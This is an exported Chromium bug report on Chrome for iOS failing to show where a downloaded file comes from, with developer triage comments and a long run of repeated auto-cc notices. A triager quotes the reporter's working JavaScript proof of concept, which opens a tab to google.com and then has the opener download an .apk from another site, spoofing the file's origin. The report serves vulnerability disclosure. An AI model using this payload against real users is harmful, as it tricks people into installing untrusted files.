# Lack of security measure for origin of downloaded files: iOS and non-iOS

| Field | Value |
|-------|-------|
| **Issue ID** | [40061023](https://issues.chromium.org/issues/40061023) |
| **Status** | Fixed |
| **Severity** | S4-Minimal |
| **Priority** | P2 |
| **Component** | Mobile>iOSWeb, UI>Browser>Downloads |
| **Platforms** | Android, Fuchsia, Linux, Mac, Windows, iOS, ChromeOS |
| **Reporter** | pr...@gmail.com |
| **Assignee** | ol...@google.com |
| **Created** | 2022-09-18 |
| **Bounty** | $1,000.00 |

## Description

**Steps to reproduce the problem:**  

We can trick users as if file was downloaded from arbitrary trusted sites on iOS Chrome since browser does not show the origin of downloaded file.

Test on: <http://pwning.click/downorigin.php>

**Problem Description:**  

Lack of security measure for origin of downloaded files on iOS Chrome

**Additional Comments:**

\*\*Chrome version: \*\* 105.0.5195.100 \*\*Channel: \*\* Stable

**OS:** iOS

## Attachments

- [Mon Aug 26 2024 14:36:00 GMT+0200 (heure d’été d’Europe centrale).png](attachments/Mon Aug 26 2024 14_36_00 GMT+0200 (heure d’été d’Europe centrale).png) (image/png, 32.7 KB)
- [iOS_Chrome_downspoof.html](attachments/iOS_Chrome_downspoof.html) (text/html, 291 B)
- [iOS_Chrome_chrome-urls_no_download.png](attachments/iOS_Chrome_chrome-urls_no_download.png) (image/png, 147.1 KB)

## Timeline

### [Deleted User] (2022-09-18)

[Empty comment from Monorail migration]

### ts...@chromium.org (2022-09-19)

For posterity, document at above location is

<body>
<a id=test href="https://www.google.com/" onclick=foo()><h1>go to google</h1></a>
</body>
<script>
var w;
var t;
var z;
function foo(){
document.getElementById("test").href="#";
w = window.open("fake");
t = setInterval('bar()',1);
}
function bar(){
if(w.location.href !== 'fake'){
document.body.innerHTML = "";
slow();
w.location.href = 'https://www.google.com';
clearInterval(t);
z = setInterval('baz()',1);
}
}
function baz(){
try{
w.location.href !== 'fake';
}
catch (e){
setTimeout("w.location.replace('https://supersuroot.org/downloads/supersu-pro.apk');", 3000);
clearInterval(z);
}
}
function slow() {
for (i=0; i<10; i++ ) {
iframe = document.createElement("iframe");
iframe.src = 'https://www.google.com/';
iframe.style = 'display:none';
document.body.appendChild(iframe);
}
}
</script>



### ts...@chromium.org (2022-09-19)

Assigning to Chrome iOS team as I don't have a device for repro. Consequently, if this is relying on some mouseover/hover text to give the impression it is coming from Google, see https://chromium.googlesource.com/chromium/src/+/master/docs/security/faq.md#where-are-the-security-indicators-located-in-the-browser-window . 

Issue would seem to affect all iOS releases, as we're talking about the absence of a feature rather than the malfunctioning of one.

[Monorail components: UI>Browser>Downloads]

### ts...@chromium.org (2022-09-19)

[Empty comment from Monorail migration]

[Monorail components: Mobile>iOSWeb]

### [Deleted User] (2022-09-19)

[Empty comment from Monorail migration]

### ts...@chromium.org (2022-09-19)

bhatiarohit/qinmin - looks like you've deal with similar iOS download issues in the past, could you take a look and/or re-assign as appropriate? Thanks!

### bh...@google.com (2022-09-19)

I have also not worked on ios before, and do not have a device. Also, reporter, it would be helpful if you can share a recording of your screen. Since the bug is about not showing the origin, I would guess this involves changes in bling.

ajuma@, can you help identify if this is a bug, and find an owner.

### aj...@chromium.org (2022-09-19)

This reproduces on desktop Chrome as well (tested on macOS), so I'm not sure we if generally treat this behavior as a security bug. Assigning back to you tsepez@ to reevaluate based on this repro-ing more widely than just iOS. Please assign back to me if you think we need to change behavior on iOS.

This site opens a new tab to google.com, and shortly thereafter, users the opener to redirect to an .apk file, which is downloaded. We don't update the omnibox URL for downloads, so the .apk is downloaded without any indication that it doesn't come from the foreground tab (on both iOS and on desktop).

### aj...@chromium.org (2022-09-19)

[Empty comment from Monorail migration]

### pr...@gmail.com (2022-10-03)

I checked that Safari shows the original URL when file is downloaded. Maybe we can add some check like that on Chrome?

### ts...@chromium.org (2022-10-05)

Hey Varun, can we treat this as a general Downloads issue?

### va...@chromium.org (2022-10-06)

=> qinmin@ since this is a general downloads issue (based on https://crbug.com/chromium/1365061#c8).

### qi...@chromium.org (2022-10-06)

ajuma@, for iOS download, does the downloaded file show the original URL on download home?

We don't really need to change omnibox URL. But on download home, we need to show the original URL of the download, so that user can differentiate whether the file is from google or some other website.
This is not really a download issue, as it is more related to download home. And iOS has their own implementation for download.

### aj...@chromium.org (2022-10-06)

Can you clarify what you mean by "download home"? We don't have a Download Manager UI in Chrome on iOS.

### qi...@chromium.org (2022-10-06)

hmmm.... I don't know if this is a security bug in this case then, if there is no download manager UI. Maybe a feature request?

### aj...@chromium.org (2022-10-06)

Yeah, I think this is a feature request that can be implemented if/when we have the equivalent of chrome://downloads as a UI surface on iOS.

Based on the comments above, it sounds like having chrome://downloads available makes this WAI on macOS, so removing that platform.

### pr...@gmail.com (2023-08-13)

We need to bump up the severity of this bug based on this impact: Users are not able to verify downloaded file's origin (attacker's URL) but only attacker manipulated legitimate site, https://www.google.com in this case- which is a Full Origin Spoof.



### aj...@chromium.org (2023-09-21)

[Empty comment from Monorail migration]

### pr...@gmail.com (2023-10-17)

Can we check downloaded origin on iOS Chrome? from my test iOS Chrome browser doesn't reveal its downloaded file's origin so this is different to desktop case and if it's not visible anywhere I believe this should be at least moderate severity.

### is...@google.com (2023-10-17)

This issue was migrated from crbug.com/chromium/1365061?no_tracker_redirect=1

[Multiple monorail components: Mobile>iOSWeb, UI>Browser>Downloads]
[Monorail mergedwith: crbug.com/chromium/1484956]
[Monorail components added to Component Tags custom field.]

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-11)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-12)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-13)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-14)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-15)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

### pe...@google.com (2024-03-16)

You have been auto-cc'ed due to this issue's component.
To update this component's auto-cc rules, visit
go/peepsi-blintz-auto-cc-rules

